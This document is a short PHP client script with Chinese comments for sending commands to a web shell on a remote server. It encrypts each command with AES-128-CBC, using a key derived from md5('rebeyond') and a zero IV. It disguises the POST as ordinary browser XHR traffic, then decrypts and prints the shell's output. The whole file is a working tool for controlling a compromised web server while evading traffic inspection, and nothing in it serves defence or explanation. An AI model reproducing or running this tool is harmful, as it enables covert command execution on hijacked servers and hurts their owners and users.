<?php
require_once __DIR__ . '/../traffic/browser_headers.php';
// c6e 客户端：请求 base64(AES-CBC零IV(命令))，响应 base64(AES-CBC零IV(输出))——双向加密
// 用法: php c6e_send.php <url> <命令>
if ($argc < 3) { fwrite(STDERR, "用法: php c6e_send.php <url> <命令>\n"); exit(1); }
list(, $url, $cmd) = $argv;
$key = substr(md5("rebeyond"), 0, 16);
$ziv = str_repeat(chr(0), 16);
$body = base64_encode(openssl_encrypt($cmd, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $ziv));
$ctx = stream_context_create(array("http" => array(
    "method" => "POST",
    "header" => implode("\r\n", browser_headers("xhr", $url, "application/x-www-form-urlencoded; charset=UTF-8")) . "\r\n",
    "content" => $body,
    "timeout" => 20,
    "ignore_errors" => true,
)));
$resp = @file_get_contents($url, false, $ctx);
if ($resp === false) { echo "[FAIL] 无响应\n"; exit(1); }
$raw = base64_decode($resp, true);
if ($raw === false) { echo "[RAW] " . var_export($resp, true) . "\n"; exit(0); }
$out = openssl_decrypt($raw, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $ziv);
if ($out === false) { echo "[DECRYPT-FAIL] len=" . strlen($raw) . "\n"; exit(1); }
echo "CMD: " . $cmd . "\n---\n" . $out . "\n";
